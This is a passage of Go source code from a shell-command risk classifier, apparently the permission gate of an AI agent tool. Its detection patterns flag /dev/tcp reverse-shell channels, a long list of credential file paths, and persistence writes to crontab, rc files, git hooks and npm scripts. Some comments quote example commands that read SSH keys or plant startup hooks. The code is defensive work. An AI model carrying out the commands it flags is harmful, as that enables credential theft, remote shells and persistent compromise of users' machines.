// without -x) still sets the variable, which a later `export NAME` or `set
// -a` hands on: the names that change how a program runs by themselves are
// judged as a plain assignment of them is.
func exportedAssignmentRisk(tokens []string) RiskClass {
	if len(tokens) == 0 {
		return Safe
	}
	exports := false
	switch commandName(tokens[0]) {
	case "export":
		exports = true
	case "declare", "typeset", "local", "readonly":
		for _, t := range tokens[1:] {
			if isShortFlagToken(t) && strings.ContainsRune(t[1:], 'x') {
				exports = true
			}
		}
	default:
		return Safe
	}
	var assignments []string
	var inner []string
	for _, t := range tokens[1:] {
		a, ok := declarationAssignment(t)
		if !ok {
			continue
		}
		name, val, _ := strings.Cut(a, "=")
		if !exports && !execControlName(name) {
			continue
		}
		assignments = append(assignments, a)
		if strings.EqualFold(name, "ENV") && strings.ContainsAny(val, "/~.") {
			inner = []string{"sh"}
		}
	}
	return envAssignmentRisk(assignments, inner)
}

// declarationAssignment returns an operand of a variable-declaring builtin
// (export, declare, typeset, local, readonly) that assigns as NAME=value:
// NAME=value itself, NAME+=value (an append, which assigns when NAME is unset,
// and whose result holds the appended text) and the element forms
// NAME[sub]=value and NAME[sub]+=value. ok is false for any other operand.
func declarationAssignment(tok string) (string, bool) {
	if isAssignment(tok) {
		return tok, true
	}
	lhs, value, found := strings.Cut(tok, "=")
	if !found {
		return "", false
	}
	lhs = strings.TrimSuffix(lhs, "+")
	if i := strings.IndexByte(lhs, '['); i > 0 && strings.HasSuffix(lhs, "]") {
		lhs = lhs[:i]
	}
	if !isValidVarName(lhs) {
		return "", false
	}
	return lhs + "=" + value, true
}

// execControlName reports a variable envAssignmentNameRisk escalates by its
// name, or by a rule of its own for its value or reader, rather than by the
// shell structure of an arbitrary value.
func execControlName(name string) bool {
	upper := strings.ToUpper(name)
	switch upper {
	case "ENV", "SHELL", "HOME", "XDG_CONFIG_HOME", "ZDOTDIR":
		return true
	}
	return envExecNames[upper] || strings.HasSuffix(upper, "PAGER") || envLibraryPathNames[upper] || transferRCNames[upper] ||
		strings.HasPrefix(upper, "GIT_CONFIG_KEY_") || strings.HasPrefix(upper, "GIT_CONFIG_VALUE_") ||
		strings.HasPrefix(upper, "GIT_TRACE2")
}

// knownSafeShellValue reports whether val names a system shell rather than
// an attacker-controlled binary. Bare basenames (bash, sh) are PATH lookups
// and treated as safe; relative paths (./bash, /tmp/bash) are not.
func knownSafeShellValue(val string) bool {
	v := strings.Trim(strings.TrimSpace(val), `"'`)
	if v == "" {
		return true
	}
	// An allowlist, not a protected-name check: it is not folded through
	// FoldPathCase, so a spelling that only names a listed shell after full
	// case folding (/bin/baſh) stays unlisted and keeps the stricter verdict.
	base := strings.ToLower(filepath.Base(v))
	if !safeShellBasenames[base] {
		return false
	}
	if !strings.Contains(v, "/") {
		return true
	}
	if strings.Contains(v, "..") || strings.HasPrefix(v, ".") {
		return false
	}
	dir := filepath.ToSlash(filepath.Clean(filepath.Dir(v)))
	return safeShellDirs[dir]
}

// gitTrace2PathValue reports whether a GIT_TRACE2* value names a file (or
// relative path) rather than the boolean/fd forms (`1`, `true`, `2`) that
// write to stderr. A path destination is an arbitrary-file write.
func gitTrace2PathValue(val string) bool {
	v := strings.Trim(strings.TrimSpace(val), `"'`)
	if v == "" {
		return false
	}
	return strings.Contains(v, "/") || strings.HasPrefix(v, ".")
}

// assignmentValueArmed reports whether an assignment value carries shell or
// URL structure that could turn it into execution when a tool passes it to
// a shell (pagers, editors, ssh commands).
func assignmentValueArmed(val string) bool {
	v := strings.TrimSpace(val)
	if v == "" {
		return false
	}
	for _, frag := range []string{"|", ";", "`", "$(", "&", "://"} {
		if strings.Contains(v, frag) {
			return true
		}
	}
	return false
}

// classifyResourceToken flags dangerous resources that may appear as any
// argument or redirect target, independent of the command verb: bash
// pseudo-device network channels (/dev/tcp, /dev/udp — reverse shells) and
// reads/writes of sensitive credential paths.
func classifyResourceToken(tok string) RiskClass {
	// /dev/tcp and /dev/udp are names bash itself recognises, not files a
	// filesystem looks up, so lower-casing is already the wider match here;
	// the credential checks below fold (isSensitivePath).
	lt := strings.ToLower(tok)
	if strings.Contains(lt, "/dev/tcp/") || strings.Contains(lt, "/dev/udp/") {
		// A shell-opened raw socket carries data in both directions, so it
		// is an upload channel, not a plain fetch.
		return NetworkUpload
	}
	if isSensitivePath(tok) {
		return SystemWrite
	}
	if isSensitiveOdekPath(tok) {
		return SystemWrite
	}
	if globNamesSensitivePath(tok) || namesAccountShellFile(tok) {
		return SystemWrite
	}
	path := expandShellTokenPath(tok)
	if memoPathExists(path) {
		if resolved, err := resolvePathTarget(path); err == nil {
			if isSensitivePath(resolved) || isSensitiveOdekPath(resolved) || credentialPathToken(resolved) {
				return SystemWrite
			}
		}
	}
	return Safe
}

// sensitivePathFragments are substrings that mark a path as carrying secrets.
// Matching is substring-based so it catches ~, /root, /home/<user>, and
// absolute variants alike. /etc/passwd is intentionally excluded — it is
// world-readable and accessed routinely, so flagging it is pure noise.
//
// This is deliberately distinct from ClassifyPath's home-sensitive-dir list:
// that classifies the *write* risk of an absolute filesystem path (for the
// file tool), whereas this flags *credential reads/writes* in a raw shell
// token (which may be ~-relative or carry an `of=`-style prefix). They
// overlap (~/.ssh, ~/.aws, ~/.gnupg) but are not interchangeable; if you add
// a credential location to one, consider whether the other needs it too.
var sensitivePathFragments = []string{
	"/etc/shadow", "/etc/gshadow", "/etc/sudoers", "/etc/ssl/private",
	"/.ssh", "id_rsa", "id_dsa", "id_ecdsa", "id_ed25519",
	"/.aws/credentials", "/.aws/config", "/.config/gcloud",
	"/.kube/config", "/.docker/config.json", "/.netrc", "/.pgpass",
	"/.git-credentials", "/.gnupg", "/.npmrc", "/.pypirc",
	"/.my.cnf", "/.mylogin.cnf",
	"/.cargo/credentials", "/.gem/credentials", "/.azure/credentials",
	"/.password-store", "/.terraform.d", "/.vault-token",
	"/.m2/settings.xml", "/.m2/settings-security.xml", "/.gradle/gradle.properties",
	"/proc/self/environ", "/environ",
}

func isSensitivePath(tok string) bool {
	for _, t := range foldReadings(tok) {
		for _, prefix := range []string{"of=", "if="} {
			if strings.HasPrefix(t, prefix) {
				t = t[len(prefix):]
				break
			}
		}
		for _, frag := range sensitivePathFragments {
			if sensitiveFragmentMatch(t, frag) {
				return true
			}
		}
	}
	return false
}

// sensitiveFragmentMatch requires path-shaped context so bare words and
// prose do not trip credential fragments: `echo id_rsa` and
// `echo "see ~/.ssh docs"` are Safe, while `cat ~/.ssh/id_rsa` and
// `cat /etc/shadow` still match.
func sensitiveFragmentMatch(tok, frag string) bool {
	if frag == "/environ" {
		// `/environ` as a raw substring matches "set /environ var".
		// Only /proc/…/environ is a credential file.
		return strings.Contains(tok, "/proc/") && strings.Contains(tok, "/environ")
	}
	if !strings.Contains(tok, frag) {
		return false
	}
	if strings.HasPrefix(frag, "/") {
		return pathBoundedContains(tok, frag)
	}
	// Basename fragments (id_rsa, …): must be a path component, not a
	// substring of an unrelated word (`my_id_rsa_backup`) and not a
	// bare search pattern (`grep id_rsa README`).
	return pathComponentEquals(tok, frag)
}

func pathBoundedContains(tok, frag string) bool {
	for idx := 0; idx <= len(tok); {
		i := strings.Index(tok[idx:], frag)
		if i < 0 {
			return false
		}
		i += idx
		after := i + len(frag)
		afterOK := after == len(tok) || tok[after] == '/' || tok[after] == '.'
		if afterOK {
			return true
		}
		idx = i + 1
	}
	return false
}

func pathComponentEquals(tok, frag string) bool {
	// Require a path separator or ~ somewhere so `grep id_rsa README`
	// (bare word) is not a credential path, while `~/.ssh/id_rsa` and
	// `/home/x/.ssh/id_rsa` still match.
	if !strings.ContainsAny(tok, "/~") {
		return false
	}
	base := tok
	if i := strings.LastIndexByte(tok, '/'); i >= 0 {
		base = tok[i+1:]
	}
	if base == frag || strings.HasPrefix(base, frag+".") {
		return true
	}
	// Also match the fragment as a complete component in the middle
	// (`…/id_rsa/…` is unusual but fail-closed).
	return strings.Contains(tok, "/"+frag+"/") || strings.HasSuffix(tok, "/"+frag)
}

// isSensitiveOdekPath reports whether tok names a ~/.odek trust anchor that
// must not be read through auto-approved Safe commands. Reading config.json,
// secrets.env, IDENTITY.md, sessions, audit logs, etc. leaks secrets or trusted
// instructions, so it escalates to SystemWrite. This mirrors the write-side
// protection in ClassifyPath and cmd/odek/file_tool.go::isProtectedOdekPath.
func isSensitiveOdekPath(tok string) bool {
	home, err := os.UserHomeDir()
	if err != nil || home == "" {
		return false
	}
	path := expandTilde(tok)
	abs, err := absPath(path)
	if err != nil {
		return false
	}
	abs = filepath.Clean(abs)
	if isOdekTrustAnchor(home, abs) {
		return true
	}
	resolvedHome, err := resolvePathTarget(home)
	if err != nil {
		return false
	}
	resolvedPath, err := resolvePathTarget(abs)
	return err == nil && isOdekTrustAnchor(resolvedHome, resolvedPath)
}

// classifyShellTokenPath expands ~ and common environment-variable shorthands
// in a shell token, strips prefixes like "of=", and returns the ClassifyPath
// result for the filesystem path it names. It lets shell commands be checked
// against the same home-sensitive-dir and rc-file lists used by the file tools,
// closing the gap where `echo x >> ~/.bashrc` was auto-allowed as local_write.
func classifyShellTokenPath(tok string) RiskClass {
	return ClassifyPath(expandShellTokenPath(tok))
}

// expandShellTokenPath strips common key=value prefixes (dd-style) and
// expands ~ / $HOME shorthands in a shell token into an absolute-ready
// path. Relative paths are returned as-is; IsPersistencePath/ClassifyPath
// resolve them against the working directory.
func expandShellTokenPath(tok string) string {
	path := tok

	// Strip common key=value prefixes used by dd and similar tools.
	for _, prefix := range []string{"of=", "if="} {
		if strings.HasPrefix(strings.ToLower(path), prefix) {
			path = path[len(prefix):]
			break
		}
	}
	// Fused fd redirects: `2>/dev/null` is a single token.
	if i := strings.IndexByte(path, '>'); i >= 0 {
		fd := path[:i]
		if fd == "" || isAllDigits(fd) {
			path = strings.TrimPrefix(path[i+1:], ">")
		}
	}
	if path == "" {
		return path
	}

	// Expand the leading tilde the way a shell does.
	path = expandTilde(path)
	// Expand $VAR / ${VAR} from the process environment — the classifier
	// runs in the same environment the shell would resolve these from, and
	// `bash $PWD/evil.sh` must gate exactly like `bash ./evil.sh`
	// (readledger $VAR-expanded paths are in scope). Unset variables
	// stay verbatim and fail the caller's stat.
	path = expandEnvVars(path)
	return path
}

// expandTilde expands a leading tilde-prefix as a shell does: `~` and `~/` are
// the caller's home, `~+` and `~-` the current and previous working
// directory, and `~name` is name's home directory. A name that does not
// resolve keeps failing closed: it is mapped to /home/<name>, so a startup
// file under it still matches the other-account home rules instead of
// silently becoming a path under the caller's own home. Anything else (a
// tilde-prefix with quoting or expansion characters) is returned unchanged.
func expandTilde(path string) string {
	if !strings.HasPrefix(path, "~") {
		return path
	}
	prefix, rest, _ := strings.Cut(path[1:], "/")
	if rest != "" || strings.HasSuffix(path, "/") {
		rest = "/" + rest
	}
	switch prefix {
	case "":
		if home, _ := os.UserHomeDir(); home != "" {
			return home + rest
		}
		return path
	case "+":
		if cwd, err := os.Getwd(); err == nil {
			return cwd + rest
		}
		return path
	case "-":
		if old := os.Getenv("OLDPWD"); old != "" {
			return old + rest
		}
		return path
	}
	if !isLoginName(prefix) {
		return path
	}
	if u, err := user.Lookup(prefix); err == nil && u.HomeDir != "" {
		return u.HomeDir + rest
	}
	return "/home/" + prefix + rest
}

// isLoginName reports whether s is shaped like an account name, the only
// tilde-prefix a shell resolves to a home directory.
func isLoginName(s string) bool {
	if s == "" || strings.Contains(s, "..") {
		return false
	}
	for i := 0; i < len(s); i++ {
		c := s[i]
		switch {
		case c >= 'a' && c <= 'z', c >= 'A' && c <= 'Z', c >= '0' && c <= '9', c == '_':
		case (c == '.' || c == '-') && i > 0:
		default:
			return false
		}
	}
	return true
}

// expandEnvVars replaces $VAR and ${VAR} occurrences with their values from
// the process environment when set; unset or malformed references are left
// verbatim.
func expandEnvVars(path string) string {
	if !strings.Contains(path, "$") {
		return path
	}
	var b strings.Builder
	b.Grow(len(path))
	for i := 0; i < len(path); {
		if path[i] != '$' {
			b.WriteByte(path[i])
			i++
			continue
		}
		rest := path[i:]
		if strings.HasPrefix(rest, "${") {
			if end := strings.IndexByte(rest, '}'); end > 2 {
				if v, ok := os.LookupEnv(rest[2:end]); ok {
					b.WriteString(v)
					i += end + 1
					continue
				}
			}
			// Malformed or unset — verbatim '$', rescan as plain text.
			b.WriteByte('$')
			i++
			continue
		}
		// $VAR form: longest [0-9A-Za-z_] run.
		j := 1
		for j < len(rest) && isShellVarByte(rest[j]) {
			j++
		}
		if j > 1 {
			if v, ok := os.LookupEnv(rest[1:j]); ok {
				b.WriteString(v)
				i += j
				continue
			}
		}
		b.WriteByte('$')
		i++
	}
	return b.String()
}

func isShellVarByte(c byte) bool {
	return c == '_' || (c >= '0' && c <= '9') || (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z')
}

// destinationCommands copy or link their source operands to a destination;
// when that destination is a directory each source lands as <dir>/<basename>.
var destinationCommands = map[string]bool{
	"cp": true, "mv": true, "install": true, "ln": true, "rsync": true,
}

// destValueShortOpts lists, per command, the short options that consume a
// value (the rest of their word, or the next word).
var destValueShortOpts = map[string]string{
	"cp": "St", "mv": "St", "ln": "St", "install": "mogSt",
	"rsync": "efBMT@",
}

// destValueLongOpts lists the long options (without the leading dashes) that
// consume a value.
var destValueLongOpts = map[string][]string{
	"cp":      {"suffix", "target-directory", "sparse"},
	"mv":      {"suffix", "target-directory"},
	"ln":      {"suffix", "target-directory"},
	"install": {"mode", "owner", "group", "suffix", "target-directory", "strip-program", "context"},
	"rsync": {"rsh", "rsync-path", "exclude", "exclude-from", "include", "include-from", "filter",
		"files-from", "log-file", "log-file-format", "backup-dir", "suffix", "partial-dir", "temp-dir",
		"compare-dest", "copy-dest", "link-dest", "port", "bwlimit", "timeout", "contimeout", "max-size",
		"min-size", "chmod", "chown", "usermap", "groupmap", "out-format", "info", "debug", "remote-option",
		"config", "address", "sockopts", "password-file", "read-batch", "write-batch", "only-write-batch",
		"block-size", "max-delete", "modify-window", "checksum-seed", "iconv", "protocol", "stop-after",
		"stop-at", "early-input", "outbuf", "compress-level", "compress-choice", "skip-compress"},
}

// maxDestSourceEntries bounds how many directory entries a source directory
// contributes when its contents (not the directory itself) land at the
// destination.
const maxDestSourceEntries = 1024

// writeDestinations returns the filesystem paths a cp/mv/install/ln/rsync
// invocation writes to: the destination operand (or -t/--target-directory
// value) and, when the destination is a directory, <dir>/<basename> for every
// source -- the file that actually lands. Paths are tilde/variable expanded.
// For rsync only the final local operand is a destination. Classification
// that looked only at the literal operands would see `cp x .git/hooks/` or
// `mv .bashrc ~/` as plain writes into a directory.
func writeDestinations(first string, tokens []string) []string {
	if !destinationCommands[first] || len(tokens) < 2 {
		return nil
	}
	shortVal := destValueShortOpts[first]
	longVal := destValueLongOpts[first]
	targetShort := first != "rsync"
	var targetDir string
	hasTarget, noTarget := false, false
	var operands []string
	endOpts := false
	for i := 1; i < len(tokens); i++ {
		tok := tokens[i]
		if endOpts || tok == "" || tok == "-" || !strings.HasPrefix(tok, "-") {
			operands = append(operands, tok)
			continue
		}
		if tok == "--" {
			endOpts = true
			continue
		}
		if strings.HasPrefix(tok, "--") {
			name, val, hasVal := strings.Cut(tok, "=")
			if first != "rsync" && len(name) >= 3 && strings.HasPrefix("--no-target-directory", name) && len(name) >= 5 {
				noTarget = true
				continue
			}
			full := ""
			for _, opt := range longVal {
				if name == "--"+opt || (first != "rsync" && len(name) >= 4 && strings.HasPrefix("--"+opt, name)) ||
					(opt == "target-directory" && first != "rsync" && len(name) >= 3 && strings.HasPrefix("--"+opt, name)) {
					full = opt
					break
				}
			}
			if full == "" {
				continue
			}
			if !hasVal && i+1 < len(tokens) {
				i++
				val = tokens[i]
			}
			if full == "target-directory" {
				targetDir, hasTarget = val, true
			}
			continue
		}
		for j := 1; j < len(tok); j++ {
			c := tok[j]
			if targetShort && c == 'T' {
				noTarget = true
			}
			if strings.IndexByte(shortVal, c) < 0 {
				continue
			}
			val := tok[j+1:]
			if val == "" && i+1 < len(tokens) {
				i++
				val = tokens[i]
			}
			if c == 't' && targetShort {
				targetDir, hasTarget = val, true
			}
			break
		}
	}

	var dests, sources []string
	dirDest := false
	switch {
	case hasTarget:
		dests, sources, dirDest = []string{targetDir}, operands, true
	case first == "rsync":
		// The last non-flag word is the destination; also consider the last
		// word overall, in case an option value was mistaken for an operand.
		if len(operands) < 2 {
			return nil
		}
		dests = []string{operands[len(operands)-1]}
		sources = operands[:len(operands)-1]
		for k := len(tokens) - 1; k >= 1; k-- {
			if last := tokens[k]; last != "" && !strings.HasPrefix(last, "-") {
				if last != dests[0] {
					dests = append(dests, last)
				}
				break
			}
		}
	case len(operands) >= 2:
		dests, sources = []string{operands[len(operands)-1]}, operands[:len(operands)-1]
	default:
		return nil
	}

	var out []string
	for _, dest := range dests {
		if first == "rsync" && isRemoteRsyncOperand(dest) {
			continue
		}
		expanded := expandShellTokenPath(dest)
		out = append(out, expanded)
		if !dirDest && !noTarget {
			dirDest = isDirectoryDestination(dest, expanded)
		}
		if !dirDest {
			continue
		}
		for _, src := range sources {
			for _, name := range destinationEntryNames(first, src) {
				out = append(out, filepath.Join(expanded, name))
			}
		}
	}
	return out
}

// isRemoteRsyncOperand reports whether an rsync operand names a remote host
// (host:path, host::module, rsync://...) rather than a local path.
func isRemoteRsyncOperand(op string) bool {
	if strings.HasPrefix(op, "rsync://") || strings.Contains(op, "::") {
		return true
	}
	colon := strings.IndexByte(op, ':')
	return colon > 0 && !strings.Contains(op[:colon], "/")
}

// isDirectoryDestination reports whether a destination operand denotes a
// directory: spelled with a trailing slash, `.`/`..`, the caller's home, or
// an existing directory.
func isDirectoryDestination(raw, expanded string) bool {
	if strings.HasSuffix(raw, "/") || strings.HasSuffix(expanded, "/") {
		return true
	}
	switch filepath.Base(expanded) {
	case ".", "..":
		return true
	}
	// The caller's home is a directory whether or not it can be statted (a
	// service account's HOME may be absent or sit behind a symlink).
	for _, home := range currentHomeDirs() {
		if filepath.Clean(expanded) == home {
			return true
		}
	}
	if st, err := os.Stat(expanded); err == nil && st.IsDir() {
		return true
	}
	return false
}

// destinationEntryNames returns the names a source operand contributes inside
// a destination directory: its basename, or -- when the operand means "the
// contents" (`dir/.`, an rsync `dir/`) -- the names of the entries it holds.
// A dot-glob such as `.b*` contributes the startup-file names it can match.
func destinationEntryNames(first, src string) []string {
	if first == "rsync" && isRemoteRsyncOperand(src) {
		_, src, _ = strings.Cut(src, ":")
	}
	expanded := expandShellTokenPath(src)
	contents := strings.HasSuffix(expanded, "/.") || (first == "rsync" && strings.HasSuffix(expanded, "/"))
	trimmed := strings.TrimRight(expanded, "/")
	if contents || filepath.Base(trimmed) == "." || filepath.Base(trimmed) == ".." {
		entries, err := os.ReadDir(strings.TrimSuffix(trimmed, "/."))
		if err != nil {
			return nil
		}
		var names []string
		for _, e := range entries {
			if len(names) >= maxDestSourceEntries {
				break
			}
			names = append(names, e.Name())
		}
		return names
	}
	base := filepath.Base(trimmed)
	if base == "" || base == "/" {
		return nil
	}
	if strings.HasPrefix(base, ".") && strings.ContainsAny(base, "*?[") {
		var names []string
		for name := range shellRCFiles {
			if ok, _ := filepath.Match(base, name); ok {
				names = append(names, name)
			}
		}
		for name := range persistenceBaseNames {
			if ok, _ := filepath.Match(base, name); ok {
				names = append(names, name)
			}
		}
		return names
	}
	return []string{base}
}

// isPersistenceWrite reports whether a shell command writes to a
// deferred-execution target or mutates a package-manager lifecycle hook
// . Checked before isSystemWrite so persistence targets keep their
// distinct, never-trust-shortcut class.
func isPersistenceWrite(first string, tokens []string) bool {
	// crontab: anything other than a pure listing installs/replaces the
	// user's crontab — `crontab file`, `crontab -`, `(crontab -l; echo …) |
	// crontab -` all persist a scheduled job.
	if first == "crontab" {
		for _, tok := range tokens[1:] {
			if tok != "-l" && tok != "--list" && tok != "--help" && tok != "--version" {
				return true
			}
		}
		return false
	}
	// git maintenance start/register install a recurring background job
	// (crontab entry, launchd plist, or systemd user timers).
	if first == "git" {
		if sub, args := gitSubcommandAndArgs(tokens); sub == "maintenance" && len(args) > 0 && (args[0] == "start" || args[0] == "register") {
			return true
		}
	}
	// Redirect targets: `echo hook >> ~/.zshrc`, `printf x > .envrc`.
	for i, tok := range tokens {
		if isRedirectToken(tok) && i+1 < len(tokens) && IsPersistencePath(expandShellTokenPath(tokens[i+1])) {
			return true
		}
	}
	// Write-command operands: `cp x .git/hooks/pre-commit`,
	// `mv y ~/.config/systemd/user/evil.service`.
	if (writePrefixes[first] && !commandOnlyReads(first, tokens)) || first == "ln" || first == "install" {
		for _, tok := range tokens[1:] {
			if isCorePersistencePath(expandShellTokenPath(tok)) {
				return true
			}
		}
	}
	// Only what is written can plant a start-time hook: the destination of a
	// copy, every operand of tee/touch/truncate, the file patch rewrites, the
	// output of uniq and split.
	for _, tok := range startupWriteOperands(first, tokens) {
		if IsPersistencePath(expandShellTokenPath(tok)) {
			return true
		}
	}
	// Directory destinations: the file that lands is <dir>/<basename(src)>.
	for _, dest := range writeDestinations(first, tokens) {
		if IsPersistencePath(dest) {
			return true
		}
	}
	// dd of= writes its output to an arbitrary path.
	if first == "dd" {
		for _, tok := range tokens {
			if strings.HasPrefix(strings.ToLower(tok), "of=") && IsPersistencePath(expandShellTokenPath(tok)) {
				return true
			}
		}
	}
	// npm lifecycle-script mutation: `npm set-script <hook> …` always
	// installs an install-time hook; `npm pkg set scripts.<hook>=…` only
	// when the key sits under scripts.
	if first == "npm" {
		for i := 1; i < len(tokens); i++ {
			lt := strings.ToLower(tokens[i])
			if lt == "set-script" {
				return true
			}
			if lt == "pkg" {
				if hasAny(tokens[i+1:], "set", "delete") && strings.Contains(strings.ToLower(strings.Join(tokens[i+1:], " ")), "scripts") {
					return true
				}
			}
		}
	}
	// jq rewriting package.json scripts: `jq '.scripts.preinstall=…' package.json`.
	if first == "jq" {
		joined := strings.ToLower(strings.Join(tokens, " "))
		if strings.Contains(joined, ".scripts") && strings.Contains(joined, "package.json") && jqAssignRe.MatchString(joined) {
			return true
		}
	}
	return false
}

// startupWriteOperands returns the operands of a write command that receive
// content: the last operand of a copy/move/link/install, every operand of
// tee, touch and truncate.
func startupWriteOperands(name string, tokens []string) []string {
	var operands []string
	for _, tok := range tokens[1:] {
		if tok != "" && !strings.HasPrefix(tok, "-") && !isRedirectToken(tok) {
			operands = append(operands, tok)
		}
	}
	switch name {
	case "cp", "mv", "install", "ln", "rsync":
		if len(operands) > 0 {
			return operands[len(operands)-1:]
		}
	case "tee", "touch", "truncate":
		return operands
	case "patch":
		// patch [-o OUT] [ORIGFILE [PATCHFILE]] rewrites ORIGFILE, or writes OUT.
		var out []string
		for i, tok := range tokens[1:] {
			if (tok == "-o" || tok == "--output") && i+2 < len(tokens) {
				out = append(out, tokens[i+2])
			} else if v, ok := strings.CutPrefix(tok, "--output="); ok {
				out = append(out, v)
			}
		}
		if len(operands) > 0 {
			out = append(out, operands[0])
		}
		return out
	case "uniq", "split", "csplit":
		// uniq IN [OUT], split FILE [PREFIX]: the second operand is written.
		if len(operands) >= 2 {
			return operands[1:2]
		}
	}
	return nil
}

// shellPathIsSensitive reports whether a shell token names a path that should
// be treated as system_write or worse. It is used for both write operands and
// general path arguments so reads of rc files and trust anchors are gated.
func shellPathIsSensitive(tok string) bool {
	cls := classifyShellTokenPath(tok)
	return Rank(cls) >= Rank(SystemWrite)
}

// shellPathIsHomeSensitive reports whether a shell token names a path under
// the user's home directory that ClassifyPath considers system_write or worse
// (e.g. ~/.bashrc, ~/.ssh/id_rsa, ~/.odek/config.json). It is narrower than
// shellPathIsSensitive so that touching /etc itself does not break the existing
// classification of commands like `cd /etc`.
func shellPathIsHomeSensitive(tok string) bool {
	home, err := os.UserHomeDir()
	if err != nil || home == "" {
		return false
	}
	path := tok
	for _, prefix := range []string{"of=", "if="} {
		if strings.HasPrefix(strings.ToLower(path), prefix) {
			path = path[len(prefix):]
			break
		}
	}
	if path == "" {
		return false
	}
	if strings.HasPrefix(path, "~") {
		path = expandTilde(path)
	} else if path == "$HOME" || strings.HasPrefix(path, "$HOME/") {
		path = home + path[len("$HOME"):]
	} else if path == "${HOME}" || strings.HasPrefix(path, "${HOME}/") {
		path = home + path[len("${HOME}"):]
	}
	abs, err := absPath(path)
	if err != nil {
		return false
	}
	abs = filepath.Clean(abs)
	// Case-fold the home-prefix comparison: on case-insensitive filesystems
	// (macOS APFS, Windows NTFS) /USERS/x/.gitconfig names the same file as
	// /Users/x/.gitconfig, and an exact-case prefix match would let a case
	// variant slip past the guard. Mirrors the folded comparisons its peers
	// apply in ClassifyPath and IsPersistencePath.
	lowerAbs, lowerHome := FoldPathCase(abs), FoldPathCase(home)
	if lowerAbs != lowerHome && !strings.HasPrefix(lowerAbs, lowerHome+"/") {
		return false
	}
	return Rank(ClassifyPath(abs)) >= Rank(SystemWrite)
}

// ── Small token helpers ────────────────────────────────────────────────

// commandName returns the program name from a token, taking the basename of
// absolute/relative paths so /bin/bash, /usr/bin/sudo and ./rm resolve to
// their command name for prefix matching.
func commandName(tok string) string {
	if strings.Contains(tok, "/") {
		return filepath.Base(tok)
	}
	return tok
}

// worstOf returns whichever class ranks higher (more severe).
func worstOf(a, b RiskClass) RiskClass {
	if Rank(b) > Rank(a) {
		return b
	}
	return a
}

// shellHasOperand reports whether a shell-interpreter invocation has a
// non-flag, non-redirect operand — i.e. a script file or process
// substitution it will execute. Bare `bash` / `sh` (interactive) has none.
func shellHasOperand(tokens []string) bool {
	for _, t := range tokens[1:] {
		if t == "" || t == "<" || isRedirectToken(t) {
			continue
		}
		if !strings.HasPrefix(t, "-") {
			return true
		}
	}
	return false
}

// shellInlineScriptIndex returns the index of the inline script of a shell
// invocation (`bash -c SCRIPT`), or -1 when the invocation has none. tokens[0]
// is the shell itself. Any short-flag cluster containing `c` (-c, -lc, -ec,
// -xc, -ce) selects inline mode; the script is then the first operand, so
// value-taking shell options (-o NAME, -O NAME, --rcfile FILE, --init-file
// FILE) and `--` are honoured instead of being mistaken for the script.
// Redirections ahead of the script are skipped with their targets.
func shellInlineScriptIndex(tokens []string) int {
	sawC := false
	for i := 1; i < len(tokens); i++ {
		t := tokens[i]
		switch {
		case t == "--":
			if sawC && i+1 < len(tokens) {
				return i + 1
			}
			return -1
		case isRedirectToken(t):
			i++ // skip the redirect target
		case strings.HasPrefix(t, "--"):
			if t == "--rcfile" || t == "--init-file" {
				i++
			}
		case len(t) > 1 && (t[0] == '-' || t[0] == '+'):
			for _, r := range t[1:] {
				switch r {
				case 'c':
					if t[0] == '-' {
						sawC = true
					}
				case 'o', 'O':
					i++ // option name follows as its own token
				}
			}
		default:
			if sawC {
				return i
			}
			return -1
		}
	}
	return -1
}

// shellInlineScript returns the inline `-c` script of a shell invocation, or
// "" when there is none.
func shellInlineScript(tokens []string) string {
	if i := shellInlineScriptIndex(tokens); i >= 0 {
		return tokens[i]
	}
	return ""
}

// hasAny reports whether any token equals one of names.
func hasAny(tokens []string, names ...string) bool {
	for _, t := range tokens {
		for _, n := range names {
			if t == n {
				return true
			}
		}
	}
	return false
}

// rsyncDeleteFlags are flags that cause rsync to delete files on the
// destination or remove them from the source — unrecoverable bulk deletion.
func hasAnyRsyncDelete(tokens []string) bool {
	for _, t := range tokens {
		if strings.HasPrefix(t, "--delete") {
			return true
		}
		switch t {
		case "--del", "--remove-source-files", "--remove-sent-files":
			return true
		}
	}
	return false
}

// isAssignment reports whether a token is a NAME=VALUE shell assignment
// (used to skip `env FOO=bar … cmd`). A leading-slash token like
// /a=b is a path, not an assignment.
func isAssignment(tok string) bool {
	eq := strings.IndexByte(tok, '=')
	if eq <= 0 || strings.HasPrefix(tok, "/") {
		return false
	}
	for _, r := range tok[:eq] {
		if r != '_' && (r < 'A' || r > 'Z') && (r < 'a' || r > 'z') && (r < '0' || r > '9') {
			return false
		}
	}
	return true
}

// isNumericish reports whether a token looks like a count or duration
// (5, 0.5, 10s, 2m) — the kind of argument timeout/nice take before the
// command they wrap.
func isNumericish(tok string) bool {
	return reNumericish.MatchString(tok)
}

var reNumericish = regexp.MustCompile(`^[0-9]+(\.[0-9]+)?[smhd]?$`)

// classifyCommand classifies a single command (no separators, no pipes).
// Wrapper stripping and pipe/segment handling happen in the callers.
func classifyCommand(tokens []string, repo *gitRepoCtx) RiskClass {
	if len(tokens) == 0 {
		return Safe
	}
	cls := classifyKnownCommand(tokens, repo)
	name := commandName(tokens[0])
	if !isKnownCommandName(name) && !specialCommandNames[name] {
		cls = worstOf(cls, Unknown)
	}
	if explicitUntrustedExecutable(tokens[0]) {
		cls = worstOf(cls, CodeExecution)
	}
	return cls
}

// manRunsProgram reports whether man options name a program to execute: the
// pager (-P PROG, fused -PPROG or inside a cluster, --pager[=PROG] and its
// unambiguous abbreviations) or the HTML browser (-H, --html).
func manRunsProgram(args []string) bool {
	for _, a := range args {
		switch {
		case a == "--":
			return false
		case strings.HasPrefix(a, "--"):
			name, _, _ := strings.Cut(a[2:], "=")
			if len(name) >= 3 && (strings.HasPrefix("pager", name) || strings.HasPrefix("html", name) || strings.HasPrefix("config-file", name)) {
				return true
			}
		case isShortFlagToken(a):
			if strings.ContainsAny(a[1:], "PHC") {
				return true
			}
		}
	}
	return false
}

// pagerFlagRunsProgram reports whether a CLI that executes its --pager value
// as a shell command (`bat`, `delta`, `ack`) was given a --pager option.
func pagerFlagRunsProgram(args []string) bool {
	for _, a := range args {
		if a == "--" {
			return false
		}
		if a == "--pager" || strings.HasPrefix(a, "--pager=") {
			return true
		}
	}
	return false
}

// aria2cRunsHook reports whether aria2c was given an event-hook option that
// executes a local program (`--on-download-*`, `--on-bt-download-complete`).
func aria2cRunsHook(args []string) bool {
	for _, a := range args {
		if a == "--" {
			return false
		}
